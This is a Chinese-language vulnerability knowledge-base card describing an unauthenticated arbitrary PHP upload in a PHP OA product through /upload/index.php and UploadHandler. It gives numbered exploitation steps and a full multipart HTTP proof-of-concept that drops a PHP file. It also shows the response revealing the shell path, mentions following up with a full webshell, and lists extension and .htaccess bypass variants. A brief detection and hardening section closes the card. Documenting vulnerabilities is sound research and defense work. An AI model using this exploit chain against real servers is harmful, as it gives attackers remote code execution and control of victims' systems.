---
id: web-generic-file-upload-oa-uploadhandler-unauth-php-webshell
title: 天生创想/苦菊 OA UploadHandler 未授权任意文件上传：/upload/index.php?userid=1 不校验后缀直接 move_uploaded_file 落地 PHP
type: scenario
domain: web
path: web/generic/file-upload
technique: oa-uploadhandler-unauth-arbitrary-extension-upload
tags:
- php
- file-upload
- unauthorized
- webshell
- oa
- cms
- uploadhandler
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V895
  verified_at: '2026-11-17T08:23:35+08:00'
  notes: 已对照原文与 30 张图逐张核对：图01 确认 UserId() 取 $_GET['userid'] 否则取 $_POST['userid'] 且入口无认证；图02-04 确认 handle_file_upload 无后缀白名单/黑名单、$append_file=false 走 else 分支 move_uploaded_file；图05 JSON 响应 files[0].url=..\/data\/uploadfile\/1\/1614235203.php、图06/07 上传 1.php 后访问回显 123 与 phpinfo(5.3.29)，链路实打通。核对修正：move_uploaded_file 行号按图04 为 1086 行（原文正文写 1074 行，实为 if($append_file) 所在行），已在卡中注明。affected_versions 已按规则 --clear：原文『当前环境』仅列 Apache2.4.39/PHP5.3.29/版本 V2019、PHPOA V4.0，属测试环境而非明确受影响区间。0x02 上传类型追加 php 与现有卡 web-generic-file-upload-admin-upload-type-setting-append-php 同场景（dedup 亦 related），跳过成立。
url: /docs/web/generic/file-upload/web-generic-file-upload-oa-uploadhandler-unauth-php-webshell/
draft: false
kb_aliases:
- 天生创想OA 任意文件上传
- 苦菊OA getshell
- UploadHandler handle_file_upload
- /upload/index.php 未授权上传
- PHPOA V4.0 上传
- userid=1 上传
---

## 一句话结论

天生创想OA/苦菊OA 的 `/upload/index.php` 在包含 `UploadHandler.php` 后直接实例化类并处理上传，`handle_file_upload()` 全程不校验文件后缀、也不校验登录 Cookie，仅用 `userid` 参数决定存储目录；攻击者无需认证即可 `multipart` 上传 `files[]=1.php`，`move_uploaded_file` 把木马落到 `/data/uploadfile/<userid>/` 并回显路径，访问即执行任意 PHP 代码。

## 原理

- `upload/index.php` 定义 `IN_TOA`、连接数据库后 `require('UploadHandler.php')` 并 `new UploadHandler()`；`UserId()` 优先取 `$_GET['userid']`，否则取 `$_POST['userid']`，没有会话/权限判断。
- `UploadHandler::handle_file_upload()` 只做 `get_file_name`、`fix_integer_overflow`、`get_upload_path` 等路径与大小处理，不存在扩展名白名单或黑名单；`$uploaded_file && is_uploaded_file($uploaded_file)` 成立且 `$append_file` 为 false 时，在 `else` 分支（图04 中第 1086 行；原文正文写作 1074 行，实为 `if ($append_file)` 那一行）执行 `move_uploaded_file($uploaded_file, $file_path)`。
- `$file_path` 由 `get_upload_path($file->name)` 生成，落在 `data/uploadfile/<userid>/` 目录下；文件名与后缀完全来自上传包（`filename="1.php"`），因此 PHP 文件直接落到 Web 可访问目录。
- 上传成功后的响应是 JSON，包含 `files[0].url`（如 `/data//uploadfile//1//1614235203.php`），可直接拼成 URL 访问；`IN_TOA` 只用于防止直接访问 `UploadHandler.php`，不影响通过 `upload/index.php` 调用。
- 由于入口不做认证，攻击者不需要后台 Cookie；`userid` 还可控制落地子目录（如传 `1` 即 `/data/uploadfile/1/`）。

## 触发条件

- 目标运行天生创想OA/苦菊OA（文中 V2019 / PHPOA V4.0），且 `/upload/index.php` 与 `UploadHandler.php` 可访问。
- Web 服务器把 `data/uploadfile/` 下 `.php` 交给 PHP 解析（默认 Apache+PHP 配置满足）。
- 上传目录可写，`file_uploads` 开启。

## 利用步骤

1. 访问 `/upload/index.php`，确认返回上传接口 JSON 或错误信息，判断入口存在。
2. 构造 `POST /upload/index.php?userid=1` 的 multipart 请求，字段名 `files[]`，文件名 `1.php`，内容为 PHP 代码。
3. 从响应 JSON 的 `files[0].url` 读取落地路径（形如 `/data//uploadfile//1//<时间戳>.php`）。
4. 访问该 URL，页面输出 `123` 与 `phpinfo()`，确认 getshell；后续可上传功能更全的 webshell 或蚁剑马。
5. 若需换目录，修改 `userid` 参数；若入口要求 POST `userid`，同样可用。

## PoC

```http
POST /upload/index.php?userid=1 HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=---------------------------115858488212690034922831875554
Content-Length: 256

-----------------------------115858488212690034922831875554
Content-Disposition: form-data; name="files[]"; filename="1.php"
Content-Type: text/plain

<?php
echo 123;
phpinfo();
?>
-----------------------------115858488212690034922831875554--
```

响应含：

```json
{"files":[{"name":"1.php","size":34,"type":"text/plain","url":"..\/data\/uploadfile\/1\/1614235203.php","deleteUrl":"..\/data\/uploadfile\/1\/?file=1.php","deleteType":"DELETE"}]}
```

访问 `http://target/data//uploadfile//1//1614235203.php`，回显 `123` 与 PHP Version 5.3.29。

## 变体与关联

- 变体：`userid` 也可从 POST 传入；若目标过滤了 `.php`，可尝试 `phtml`、`php5`、大小写、多后缀（取决于 Apache 解析配置），但本例代码完全不校验后缀，无需绕过。
- 变体：上传目录若被 Nginx 配置为不解析 PHP，可尝试 `.htaccess`（Apache）或改传其他可执行后缀。
- 关联：[[web-generic-file-upload-admin-upload-type-setting-append-php]]（另一条需后台改白名单的上传链）、[[web-generic-file-upload-zbzcms-three-unauth-upload-php-webshell]]（未授权上传同类）。

## 检测与防御

- 检测：`/upload/index.php` 出现 `multipart` 上传 `.php`/`phtml` 文件；响应 JSON 中出现 `data/uploadfile` 路径；上传目录内出现脚本文件并被 HTTP 访问。
- 防御：上传接口加入认证与授权；服务端强制扩展名白名单并重命名文件；上传目录禁止脚本解析（`php_admin_flag engine off`、Nginx `location ~ \.php$ { deny all; }`）。
- 加固：上传目录与 Web 根分离；限制上传大小与 Content-Type；对 `userid` 做身份绑定，不使用客户端可控目录名。
